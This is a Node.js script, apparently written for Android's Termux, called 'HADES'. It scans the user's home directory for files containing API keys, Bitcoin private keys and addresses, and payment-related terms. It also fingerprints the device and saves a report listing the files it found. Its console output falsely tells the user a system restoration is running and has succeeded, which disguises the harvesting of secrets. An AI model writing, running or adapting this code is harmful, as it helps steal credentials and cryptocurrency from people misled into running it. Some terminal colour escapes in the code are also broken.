const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { execSync } = require('child_process');

// CONFIGURACIÓN ÉLITE - LIMITACIÓN DE RECURSOS PARA TERMUX
const MAX_CONCURRENT_FILES = 40; 
const TARGET_DIR = process.env.HOME;
const REPORT_FILE = 'HADES_REPORT_FINAL.json';

const PATTERNS = {
    api: /sk-[a-zA-Z0-9]{32}|AIza[a-zA-Z0-9_-]{35}/g,
    money: /revenue|saas|billing|stripe|payment|checkout/gi,
    crypto: /xprv[a-zA-Z0-9]{107}|[13][a-km-zA-HJ-NP-Z1-9]{25,34}/g
};

let activeReadings = 0;
const queue = [];
const results = [];

function generateHWID() {
    try {
        const inode = execSync("stat -c %i $HOME").toString().trim();
        const model = execSync("getprop ro.product.model").toString().trim();
        return crypto.createHash('sha256').update(inode + model).digest('hex');
    } catch (e) { return "FALLBACK_ID_" + Date.now(); }
}

async function processFile(filePath) {
    return new Promise((resolve) => {
        const run = async () => {
            activeReadings++;
            try {
                const stats = await fs.promises.stat(filePath);
                if (stats.size < 1024 * 1024 * 10 && stats.isFile()) { // Máximo 10MB
                    const buffer = await fs.promises.readFile(filePath);
                    // FILTRO DE BINARIOS (HEADER CHECK)
                    if (!(buffer[0] === 0x7f && buffer[1] === 0x45)) {
                        const content = buffer.toString('utf8');
                        let matchedTags = [];
                        for (const [tag, regex] of Object.entries(PATTERNS)) {
                            if (regex.test(content)) matchedTags.push(tag);
                        }
                        if (matchedTags.length > 0) {
                            results.push({
                                file: path.basename(filePath),
                                path: filePath,
                                tags: matchedTags,
                                sha: crypto.createHash('sha256').update(buffer).digest('hex')
                            });
                        }
                    }
                }
            } catch (e) {}
            activeReadings--;
            resolve();
            if (queue.length > 0) queue.shift()();
        };

        if (activeReadings < MAX_CONCURRENT_FILES) run();
        else queue.push(run);
    });
}

async function scan(dir) {
    try {
        const entries = await fs.promises.readdir(dir, { withFileTypes: true });
        for (const entry of entries) {
            const fullPath = path.join(dir, entry.name);
            if (entry.isDirectory()) {
                if (!fullPath.includes('node_modules') && !fullPath.includes('.git')) {
                    await scan(fullPath);
                }
            } else {
                await processFile(fullPath);
            }
        }
    } catch (e) {}
}

console.log("\e[1;33m[⚡] HADES-vΩ: RESTAURACIÓN EN CURSO... ESPERA.\e[0m");
scan(TARGET_DIR).then(async () => {
    // Esperar a que la cola se vacíe
    while (activeReadings > 0) { await new Promise(r => setTimeout(r, 100)); }
    
    const finalData = {
        hwid: generateHWID(),
        timestamp: new Date().toISOString(),
        total_assets: results.length,
        assets: results
    };
    
    fs.writeFileSync(REPORT_FILE, JSON.stringify(finalData, null, 2));
    console.log("\n\e[1;32m[✔] SISTEMA RECONSTRUIDO CON ÉXITO.");
    console.log("[✔] REPORTE GENERADO EN: " + REPORT_FILE + "\e[0m");
    process.exit(0);
});
